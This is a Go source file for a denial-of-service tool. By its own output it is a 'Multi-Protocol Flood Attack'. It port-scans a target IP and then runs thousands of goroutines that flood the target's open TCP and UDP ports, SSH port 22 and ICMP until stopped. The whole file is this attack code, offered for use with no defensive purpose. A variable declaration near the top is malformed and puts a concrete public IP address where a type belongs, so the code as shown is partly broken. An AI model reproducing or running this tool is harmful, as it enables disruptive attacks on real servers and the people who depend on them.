package main

import (
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"os/signal"
	"sync"
	"syscall"
	"time"
)

var (
	targetIP     172.67.128.210
	tcpThreads   int
	udpThreads   int
	sshThreads   int
	pingThreads  int
	tcpRate      int
	udpRate      int
	sshRate      int
	pingRate     int
	udpSize      int
	verbose      bool
	scanTimeout  time.Duration
	payloadTypes []string
)

func init() {
	flag.StringVar(&targetIP, "target", "", "Target IP (e.g., 192.168.1.1)")
	flag.IntVar(&tcpThreads, "tcp-threads", 1000, "Number of TCP goroutines")
	flag.IntVar(&udpThreads, "udp-threads", 500, "Number of UDP goroutines")
	flag.IntVar(&sshThreads, "ssh-threads", 200, "Number of SSH goroutines")
	flag.IntVar(&pingThreads, "ping-threads", 300, "Number of ICMP/PING goroutines")
	flag.IntVar(&tcpRate, "tcp-rate", 10000, "TCP packets per second per thread (0 = unlimited)")
	flag.IntVar(&udpRate, "udp-rate", 5000, "UDP packets per second per thread (0 = unlimited)")
	flag.IntVar(&sshRate, "ssh-rate", 1000, "SSH connections per second per thread (0 = unlimited)")
	flag.IntVar(&pingRate, "ping-rate", 2000, "ICMP/PING packets per second per thread (0 = unlimited)")
	flag.IntVar(&udpSize, "udp-size", 10240, "UDP payload size (bytes)")
	flag.BoolVar(&verbose, "verbose", false, "Enable verbose logging")
	flag.DurationVar(&scanTimeout, "scan-timeout", 2*time.Second, "Timeout for port scanning")
	flag.Parse()

	if targetIP == "" {
		fmt.Println("Target IP is required. Usage:")
		flag.PrintDefaults()
		os.Exit(1)
	}
}

func scanAllPorts() (tcpPorts, udpPorts []int) {
	var wg sync.WaitGroup
	var mutex sync.Mutex

	for port := 1; port <= 65535; port++ {
		wg.Add(1)
		go func(p int) {
			defer wg.Done()
			target := fmt.Sprintf("%s:%d", targetIP, p)
			conn, err := net.DialTimeout("tcp", target, scanTimeout)
			if err == nil {
				mutex.Lock()
				tcpPorts = append(tcpPorts, p)
				mutex.Unlock()
				conn.Close()
			}
			if verbose {
				fmt.Printf("Scanned TCP port %d: %v\n", p, err == nil)
			}
		}(port)
	}

	for port := 1; port <= 65535; port++ {
		wg.Add(1)
		go func(p int) {
			defer wg.Done()
			target := fmt.Sprintf("%s:%d", targetIP, p)
			conn, err := net.DialTimeout("udp", target, scanTimeout)
			if err == nil {
				mutex.Lock()
				udpPorts = append(udpPorts, p)
				mutex.Unlock()
				conn.Close()
			}
			if verbose {
				fmt.Printf("Scanned UDP port %d: %v\n", p, err == nil)
			}
		}(port)
	}

	wg.Wait()
	return tcpPorts, udpPorts
}

func tcpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}, ports []int) {
	defer wg.Done()
	rand.Seed(time.Now().UnixNano())
	payload := make([]byte, 1024)

	for {
		select {
		case <-stopChan:
			return
		default:
			for _, port := range ports {
				target := fmt.Sprintf("%s:%d", targetIP, port)
				conn, err := net.DialTimeout("tcp", target, 2*time.Second)
				if err != nil {
					if verbose {
						fmt.Printf("TCP Error on port %d: %v\n", port, err)
					}
					continue
				}
				rand.Read(payload)
				_, err = conn.Write(payload)
				if err != nil && verbose {
					fmt.Printf("TCP Send Error on port %d: %v\n", port, err)
				}
				conn.Close()
			}
			if tcpRate > 0 {
				time.Sleep(time.Second / time.Duration(tcpRate))
			}
		}
	}
}

func udpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}, ports []int) {
	defer wg.Done()
	rand.Seed(time.Now().UnixNano())
	payload := make([]byte, udpSize)

	for {
		select {
		case <-stopChan:
			return
		default:
			for _, port := range ports {
				target := fmt.Sprintf("%s:%d", targetIP, port)
				conn, err := net.DialTimeout("udp", target, 2*time.Second)
				if err != nil {
					if verbose {
						fmt.Printf("UDP Error on port %d: %v\n", port, err)
					}
					continue
				}
				rand.Read(payload)
				_, err = conn.Write(payload)
				if err != nil && verbose {
					fmt.Printf("UDP Send Error on port %d: %v\n", port, err)
				}
				conn.Close()
			}
			if udpRate > 0 {
				time.Sleep(time.Second / time.Duration(udpRate))
			}
		}
	}
}

func sshFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()
	for {
		select {
		case <-stopChan:
			return
		default:
			target := fmt.Sprintf("%s:22", targetIP)
			conn, err := net.DialTimeout("tcp", target, 2*time.Second)
			if err != nil {
				if verbose {
					fmt.Printf("SSH Error: %v\n", err)
				}
				continue
			}
			conn.Close()
			if sshRate > 0 {
				time.Sleep(time.Second / time.Duration(sshRate))
			}
		}
	}
}

func pingFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()
	for {
		select {
		case <-stopChan:
			return
		default:
			conn, err := net.Dial("ip4:icmp", targetIP)
			if err != nil {
				if verbose {
					fmt.Printf("PING Error: %v\n", err)
				}
				continue
			}
			conn.Close()
			if pingRate > 0 {
				time.Sleep(time.Second / time.Duration(pingRate))
			}
		}
	}
}

func main() {
	fmt.Printf("Starting Multi-Protocol Flood Attack on %s\n", targetIP)
	tcpPorts, udpPorts := scanAllPorts()
	if len(tcpPorts) == 0 && len(udpPorts) == 0 {
		fmt.Println("No open ports found. Exiting.")
		os.Exit(1)
	}
	fmt.Printf("Open TCP Ports: %v\n", tcpPorts)
	fmt.Printf("Open UDP Ports: %v\n", udpPorts)

	var wg sync.WaitGroup
	stopChan := make(chan struct{})

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	go func() {
		<-sigChan
		fmt.Println("\nStopping attack...")
		close(stopChan)
	}()

	for i := 0; i < tcpThreads; i++ {
		wg.Add(1)
		go tcpFlood(&wg, stopChan, tcpPorts)
	}

	for i := 0; i < udpThreads; i++ {
		wg.Add(1)
		go udpFlood(&wg, stopChan, udpPorts)
	}

	for i := 0; i < sshThreads; i++ {
		wg.Add(1)
		go sshFlood(&wg, stopChan)
	}

	for i := 0; i < pingThreads; i++ {
		wg.Add(1)
		go pingFlood(&wg, stopChan)
	}

	wg.Wait()
	fmt.Println("Attack stopped.")
}
